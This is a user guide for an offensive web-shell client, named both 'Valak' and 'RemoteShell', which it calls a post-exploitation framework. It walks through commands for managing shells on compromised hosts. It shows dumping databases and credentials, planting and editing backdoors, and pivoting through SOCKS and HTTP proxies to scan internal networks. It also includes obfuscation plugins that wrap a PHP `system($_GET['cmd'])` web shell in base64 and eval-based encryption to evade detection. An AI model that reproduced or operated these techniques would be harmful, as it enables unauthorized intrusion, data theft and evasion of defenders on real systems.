# Advanced Features Guide

Complete guide to Valak's advanced capabilities including session management, SQL console, file editing, proxy servers, multi-target mode, and obfuscation plugins.

## Table of Contents

- [Session Management](#session-management)
- [Interactive SQL Console](#interactive-sql-console)
- [File Editing with Local Editor](#file-editing-with-local-editor)
- [Proxy Server Mode](#proxy-server-mode)
- [Multi-Target Management](#multi-target-management)
- [Custom Obfuscation Plugins](#custom-obfuscation-plugins)
- [Tab Completion](#tab-completion)

---

## Session Management

Save and restore shell sessions for quick reconnection and workflow continuity.

### Save Current Session

```bash
valak> session save production_web
[+] Session saved: /home/user/.valak/sessions/production_web.json
```

**What it saves:**
- Endpoint URL
- Connection parameters (method, encoding, timeout)
- Custom headers
- Proxy configuration
- Command history
- Encryption settings
- Session notes

### Load Saved Session

```bash
valak> session load production_web
[+] Loaded session: production_web
Endpoint: http://target.com/shell.php
Commands in history: 45
```

### List All Sessions

```bash
valak> session list
```

**Output:**
```
┌─────────────────────┬──────────────────────────┬─────────────────────┐
│ Name                │ Endpoint                 │ Created             │
├─────────────────────┼──────────────────────────┼─────────────────────┤
│ production_web      │ http://target.com/shell  │ 2025-11-07 10:30:45 │
│ staging_api         │ https://api.staging.com  │ 2025-11-06 14:22:10 │
│ dev_test            │ http://localhost/test    │ 2025-11-05 09:15:33 │
└─────────────────────┴──────────────────────────┴─────────────────────┘
```

### Delete Session

```bash
valak> session delete old_session
[+] Session deleted: old_session
```

### Session File Location

Sessions are stored in: `~/.valak/sessions/`

Each session is a JSON file containing all connection parameters and history.

### Use Cases

**1. Quick Reconnection**
- Save session after successful connection
- Load instantly without re-entering parameters

**2. Multiple Environments**
- Save sessions for dev, staging, production
- Switch between environments easily

**3. Command History Preservation**
- Review previously executed commands
- Replay common workflows

**4. Team Collaboration**
- Export session files
- Share connection configurations

---

## Interactive SQL Console

Full-featured SQL console with persistent connections, query history, and formatted output.

### Connect to Database

**MySQL:**
```bash
valak> sql-console mysql user:password@localhost/database_name
[+] Connected to mysql database: database_name

Interactive SQL Console - MYSQL
Type 'exit' or 'quit' to return, '\h' for help

database_name=# 
```

**PostgreSQL:**
```bash
valak> sql-console postgres user:password@localhost/database_name
```

**SQLite:**
```bash
valak> sql-console sqlite /path/to/database.db
```

### SQL Console Commands

**Execute Queries:**
```sql
database_name=# SELECT * FROM users LIMIT 5;
```

**Multi-line Queries:**
```sql
database_name=# SELECT u.id, u.name, o.total
database_name-# FROM users u
database_name-# JOIN orders o ON u.id = o.user_id
database_name-# WHERE o.total > 100;
```

**Special Commands:**
```
\h                  - Show help
\l                  - List all databases
\c <database>       - Switch to database
\dt, \d             - List all tables
\d <table>          - Describe table structure
\s                  - Show query history
\q, exit, quit      - Exit SQL console
```

### Query Examples

**1. Select Data**
```sql
database_name=# SELECT * FROM users WHERE active = 1;

┌────┬──────────┬───────────────────┬────────┐
│ id │ name     │ email             │ active │
├────┼──────────┼───────────────────┼────────┤
│ 1  │ Alice    │ alice@example.com │ 1      │
│ 2  │ Bob      │ bob@example.com   │ 1      │
│ 5  │ Charlie  │ charlie@email.com │ 1      │
└────┴──────────┴───────────────────┴────────┘
(3 rows)
```

**2. Insert Data**
```sql
database_name=# INSERT INTO users (name, email) VALUES ('David', 'david@example.com');
QUERY_SUCCESS: 1 rows affected
```

**3. Update Data**
```sql
database_name=# UPDATE users SET active = 0 WHERE id = 5;
QUERY_SUCCESS: 1 rows affected
```

**4. Complex Joins**
```sql
database_name=# SELECT u.name, COUNT(o.id) as order_count, SUM(o.total) as total_spent
database_name-# FROM users u
database_name-# LEFT JOIN orders o ON u.id = o.user_id
database_name-# GROUP BY u.id, u.name
database_name-# ORDER BY total_spent DESC;
```

### Database Operations

**List Databases:**
```sql
database_name=# \l

┌─────────────────────┐
│ Database            │
├─────────────────────┤
│ production_db       │
│ staging_db          │
│ test_db             │
└─────────────────────┘
```

**Switch Database:**
```sql
database_name=# \c production_db
[+] Switched to database: production_db
```

**List Tables:**
```sql
production_db=# \dt

┌─────────────────────┐
│ Table               │
├─────────────────────┤
│ users               │
│ orders              │
│ products            │
│ sessions            │
└─────────────────────┘
```

**Describe Table:**
```sql
production_db=# \d users

┌─────────────┬──────────────┬─────────────┐
│ Field       │ Type         │ Null        │
├─────────────┼──────────────┼─────────────┤
│ id          │ int(11)      │ NO          │
│ name        │ varchar(100) │ NO          │
│ email       │ varchar(255) │ YES         │
│ created_at  │ datetime     │ YES         │
└─────────────┴──────────────┴─────────────┘
```

### Use Cases

**1. Database Reconnaissance**
- Enumerate databases and tables
- Examine table structures
- Find sensitive data

**2. Data Extraction**
- Export user credentials
- Dump sensitive tables
- Extract configuration data

**3. Database Modification**
- Create admin users
- Modify permissions
- Inject backdoor data

**4. Interactive Analysis**
- Run complex queries
- Join multiple tables
- Aggregate and analyze data

---

## File Editing with Local Editor

Edit remote files using your preferred local editor with automatic download and upload.

### Edit Remote File

```bash
valak> edit /var/www/html/config.php
[*] Downloading /var/www/html/config.php...
[*] Opening in nano...
```

**Workflow:**
1. File downloads to temporary location
2. Opens in your default editor (EDITOR environment variable)
3. On save and exit, compares hashes
4. If modified, creates backup and uploads changes

### Specify Editor

```bash
valak> edit /etc/config.ini vim
[*] Opening in vim...
```

**Supported Editors:**
- nano
- vim/vi
- emacs
- code (VS Code)
- gedit
- Any editor in PATH

### Editor Detection Order

1. `$VISUAL` environment variable
2. `$EDITOR` environment variable
3. Auto-detect: nano → vim → vi → emacs → code → gedit

### Backup Creation

By default, creates backup before uploading:
```
Original:  /var/www/html/config.php
Backup:    /var/www/html/config.php.backup
```

### Examples

**1. Edit Configuration File**
```bash
valak> edit /etc/nginx/nginx.conf
[*] Downloading /etc/nginx/nginx.conf...
[*] Opening in vim...
# ... make changes in editor ...
[*] Creating backup at /etc/nginx/nginx.conf.backup...
[*] Uploading changes to /etc/nginx/nginx.conf...
[+] File updated successfully
```

**2. Edit Web Shell**
```bash
valak> edit /var/www/backdoor.php nano
[*] Downloading /var/www/backdoor.php...
[*] Opening in nano...
# ... modify code ...
[+] File updated successfully
```

**3. No Changes**
```bash
valak> edit /tmp/test.txt
[*] Downloading /tmp/test.txt...
[*] Opening in nano...
# ... exit without changes ...
[!] No changes detected
```

### Use Cases

**1. Configuration Editing**
- Modify application configs
- Update web server settings
- Edit environment files

**2. Code Modification**
- Update web shells
- Patch vulnerabilities
- Inject backdoors

**3. Script Development**
- Write automation scripts
- Test code changes
- Develop exploits

---

## Proxy Server Mode

Route traffic through compromised host using HTTP or SOCKS proxy server.

### HTTP Proxy Server

**Start HTTP Proxy:**
```bash
valak> proxy start http 127.0.0.1:8080
[+] HTTP Proxy started on 127.0.0.1:8080
[*] Configure your browser/tools to use: http://127.0.0.1:8080
```

**Use Proxy:**
```bash
# Configure browser proxy
Browser → Settings → Proxy → HTTP: 127.0.0.1:8080

# Use with curl
curl --proxy http://127.0.0.1:8080 http://internal-server/

# Use with wget
wget -e use_proxy=yes -e http_proxy=127.0.0.1:8080 http://internal-server/
```

**Stop Proxy:**
```bash
valak> proxy stop
[*] Stopping proxy server...
[+] Proxy server stopped
```

### SOCKS Proxy Server

**Start SOCKS Proxy:**
```bash
valak> proxy start socks 127.0.0.1:1080
[+] SOCKS5 Proxy started on 127.0.0.1:1080
[*] Configure your tools to use: socks5://127.0.0.1:1080
```

**Use SOCKS Proxy:**
```bash
# Configure browser
Browser → Settings → Proxy → SOCKS5: 127.0.0.1:1080

# Use with curl
curl --socks5 127.0.0.1:1080 http://internal-server/

# Use with proxychains
echo "socks5 127.0.0.1 1080" >> /etc/proxychains.conf
proxychains nmap internal-network
```

### Custom Port and Host

**Bind to specific interface:**
```bash
valak> proxy start http 0.0.0.0:9090
[+] HTTP Proxy started on 0.0.0.0:9090
```

**Use non-standard port:**
```bash
valak> proxy start socks 127.0.0.1:9999
[+] SOCKS5 Proxy started on 127.0.0.1:9999
```

### Use Cases

**1. Network Pivoting**
- Access internal network through compromised host
- Bypass firewall restrictions
- Route tools through proxy

**2. Traffic Tunneling**
- Hide source IP address
- Tunnel database connections
- Access restricted services

**3. Scanning Internal Networks**
```bash
# Start proxy on compromised host
valak> proxy start socks 127.0.0.1:1080

# In another terminal, scan internal network
proxychains nmap -sT 10.0.0.0/24 -p 22,80,443,3306
```

**4. Access Internal Web Apps**
```bash
# Start HTTP proxy
remoteshell> proxy start http 127.0.0.1:8080

# Configure browser to use proxy
# Access http://internal-webapp.local/
```

### Limitations

- Full SOCKS5 implementation in development
- Some protocols may not work correctly
- Performance depends on shell execution speed

---

## Multi-Target Management

Manage multiple shell connections and switch between targets seamlessly.

### Add Target

```bash
remoteshell> target add prod http://production.com/shell.php
[+] Added target: prod
```

**With Parameters:**
```bash
remoteshell> target add staging http://staging.com/shell.php
```

### List Targets

```bash
remoteshell> target list
```

**Output:**
```
┌────────┬──────────┬──────────────────────────────┬────────┬──────────┐
│ Active │ Name     │ Endpoint                     │ Method │ Encoding │
├────────┼──────────┼──────────────────────────────┼────────┼──────────┤
│ [*]    │ prod     │ http://production.com/shell  │ POST   │ none     │
│        │ staging  │ http://staging.com/shell     │ POST   │ none     │
│        │ dev      │ http://localhost/test.php    │ GET    │ base64   │
└────────┴──────────┴──────────────────────────────┴────────┴──────────┘
```

### Switch Target

```bash
remoteshell> target switch staging
[+] Switched to target: staging
```

Now all commands execute on the staging target.

### Remove Target

```bash
remoteshell> target remove dev
[+] Removed target: dev
```

### Execute on All Targets

While not directly supported in interactive mode, you can script multi-target commands:

```python
from lib.target_manager import TargetManager

manager = TargetManager()
manager.add_target("web1", "http://web1.com/shell.php")
manager.add_target("web2", "http://web2.com/shell.php")

results = manager.execute_on_all("whoami", execute_func)
```

### Use Cases

**1. Multiple Compromised Hosts**
- Manage access to multiple servers
- Switch between targets quickly
- Execute same command on all

**2. Different Environments**
- Development, staging, production shells
- Testing vs production servers
- Different applications

**3. Organized Workflow**
```bash
# Setup
remoteshell> target add web http://web.com/shell.php
remoteshell> target add db http://db.com/shell.php
remoteshell> target add api http://api.com/shell.php

# Work on different targets
remoteshell> target switch web
remoteshell> whoami

remoteshell> target switch db
remoteshell> whoami
```

---

## Custom Obfuscation Plugins

Extend shell obfuscation with custom plugins for enhanced evasion.

### Built-in Plugins

**1. base64_strings** - Encode strings as base64
**2. xor_encrypt** - XOR encrypt code sections
**3. variable_rename** - Randomize variable names
**4. dead_code** - Insert unreachable code

### Using Obfuscation Plugins

```python
from lib.obfuscation_plugins import PluginManager

# Initialize plugin manager
manager = PluginManager()

# List available plugins
print(manager.list_plugins())
# ['base64_strings', 'xor_encrypt', 'variable_rename', 'dead_code']

# Apply single plugin
code = "<?php system($_GET['cmd']); ?>"
obfuscated = manager.apply_plugin('base64_strings', code, 'php')

# Apply multiple plugins
obfuscated = manager.apply_plugins(
    ['variable_rename', 'base64_strings', 'dead_code'],
    code,
    'php'
)
```

### Create Custom Plugin

**File: `~/.remoteshell/plugins/rot13_plugin.py`**

```python
from lib.obfuscation_plugins import ObfuscationPlugin
import codecs

class ROT13Plugin(ObfuscationPlugin):
    """ROT13 encode strings."""
    
    name = "rot13"
    description = "ROT13 encode all strings"
    supported_languages = ["php", "python"]
    
    def obfuscate(self, code: str, language: str) -> str:
        """Apply ROT13 to strings."""
        import re
        
        if language == "php":
            def encode_string(match):
                content = match.group(1)
                encoded = codecs.encode(content, 'rot13')
                return f'str_rot13("{encoded}")'
            
            return re.sub(r'"([^"]+)"', encode_string, code)
        
        return code
```

### Load Custom Plugins

```python
from lib.obfuscation_plugins import PluginManager

# Load plugins from directory
manager = PluginManager(plugins_dir="~/.remoteshell/plugins")

# Use custom plugin
code = "<?php echo 'Hello World'; ?>"
obfuscated = manager.apply_plugin('rot13', code, 'php')
```

### Plugin System Architecture

**Base Class: `ObfuscationPlugin`**
```python
class ObfuscationPlugin(ABC):
    name: str                          # Plugin identifier
    description: str                   # Human-readable description
    supported_languages: List[str]     # Languages plugin supports
    
    @abstractmethod
    def obfuscate(self, code: str, language: str) -> str:
        """Transform code."""
        pass
    
    def can_handle(self, language: str) -> bool:
        """Check language support."""
        pass
```

### Advanced Plugin Example

**Custom Encryption Plugin:**

```python
from lib.obfuscation_plugins import ObfuscationPlugin
import base64
import random
import string

class AESEncryptPlugin(ObfuscationPlugin):
    name = "aes_encrypt"
    description = "AES encrypt entire payload"
    supported_languages = ["php"]
    
    def __init__(self):
        self.key = self._generate_key()
    
    def _generate_key(self):
        return ''.join(random.choices(string.ascii_letters + string.digits, k=32))
    
    def obfuscate(self, code: str, language: str) -> str:
        if language != "php":
            return code
        
        # Use PHP's openssl_encrypt
        encrypted_b64 = base64.b64encode(code.encode()).decode()
        
        return f"""<?php
$key = '{self.key}';
$encrypted = base64_decode('{encrypted_b64}');
$iv = openssl_random_pseudo_bytes(16);
$decrypted = openssl_decrypt($encrypted, 'AES-256-CBC', $key, 0, $iv);
eval($decrypted);
?>"""
```

### Use Cases

**1. Custom Encoding**
- Company-specific encoding schemes
- Proprietary obfuscation methods
- Domain-specific transformations

**2. Advanced Evasion**
- Custom encryption algorithms
- Polymorphic code generation
- Anti-analysis techniques

**3. Language-Specific Optimizations**
- PHP-specific obfuscation
- Python bytecode tricks
- JavaScript minification

---

## Tab Completion

Auto-complete commands, modules, and options for faster interaction.

### Enabled Automatically

Tab completion activates automatically when readline is available:

```
remoteshell> fi<TAB>
remoteshell> file_ops <TAB><TAB>
upload  download  ls  find  grep  cat  rm  cp  chmod  mkdir

remoteshell> file_ops up<TAB>
remoteshell> file_ops upload
```

### Completion Scopes

**1. Module Names:**
```
remoteshell> fi<TAB>
→ file_ops
```

**2. Module Commands:**
```
remoteshell> file_ops d<TAB><TAB>
download  delete

remoteshell> file_ops do<TAB>
→ file_ops download
```

**3. Shell Commands:**
```
remoteshell> ses<TAB>
→ session

remoteshell> session <TAB><TAB>
save  load  list  delete
```

### Available Completions

**Modules:**
- file_ops
- system_ops
- network_ops
- sql_ops
- audit_ops

**Shell Commands:**
- exit, quit
- help, clear
- history
- session
- sql-console
- edit
- proxy
- target

**Module Commands:**
- file_ops: upload, download, ls, find, grep, cat, rm, cp, chmod, mkdir, mv, touch, head, tail
- system_ops: info, whoami, env, ps, kill, killall, exec, service, users, who, uptime, df, du, free
- network_ops: scan, ping, traceroute, ifconfig, route, dns, resolve, reverse, test, download, netstat
- sql_ops: connect, query, databases, tables, describe, export, import, backup, restore
- audit_ops: history, log, hash, verify, monitor, check, auth, collect

### Configuration

Tab completion uses the system's readline library. Configure in `~/.inputrc`:

```
# Case-insensitive completion
set completion-ignore-case on

# Show all completions immediately
set show-all-if-ambiguous on

# Cycle through completions
TAB: menu-complete
```

---

## Summary

These advanced features transform RemoteShell from a simple web shell client into a comprehensive post-exploitation framework:

**Session Management** - Save and restore connections
**SQL Console** - Interactive database access with full SQL support
**File Editor** - Edit remote files with local tools
**Proxy Server** - Network pivoting through HTTP/SOCKS
**Multi-Target** - Manage multiple shells simultaneously
**Obfuscation Plugins** - Extensible code transformation system
**Tab Completion** - Faster command input and discovery

All features integrate seamlessly into the interactive shell interface while maintaining the clean, production-ready codebase.

**Version:** 2.0.0  
**Last Updated:** 2025-11-07

